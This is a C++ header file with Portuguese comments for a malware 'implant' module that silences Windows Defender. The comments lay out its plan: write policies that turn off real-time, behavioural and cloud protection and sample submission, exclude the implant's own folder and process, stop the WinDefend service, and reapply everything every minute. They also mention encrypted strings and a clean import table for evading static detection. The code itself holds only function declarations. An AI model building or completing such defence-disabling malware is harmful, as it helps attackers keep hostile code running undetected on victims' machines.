// language: C++, file: defender_guard.h
// Camada anti-barulho do Windows Defender.
//
// O que faz, em ordem:
//   1. grava as politicas que desligam tempo real, comportamento, IOAV,
//      envio de amostra e nuvem (funciona em maquina com Tamper OFF);
//   2. adiciona exclusao de pasta e de processo do proprio implant;
//   3. tenta parar/desabilitar o servico WinDefend;
//   4. reaplica tudo a cada volta do vigia, porque o Windows reverte.
//
// Com Tamper Protection ligado (padrao em Win11 recente) os passos 1-3 sao
// negados pelo proprio Windows: nao ha bypass legitimo, e este modulo NAO
// tenta explorar o PPL do MsMpEng. Nesse caso quem segura e a parte estatica
// (strings cifradas, IAT limpa) e a parte comportamental do resto do binario.

#ifndef DEFENDER_GUARD_H
#define DEFENDER_GUARD_H

namespace defender {

// Tenta silenciar agora. Devolve quantas acoes deram certo (0 = tudo negado).
int install();

// Vigia: reaplica a cada ~60s enquanto o processo viver.
void guard_start();
void guard_stop();

// true quando o servico do Defender esta rodando (para telemetria do painel).
bool service_running();

}  // namespace defender

#endif
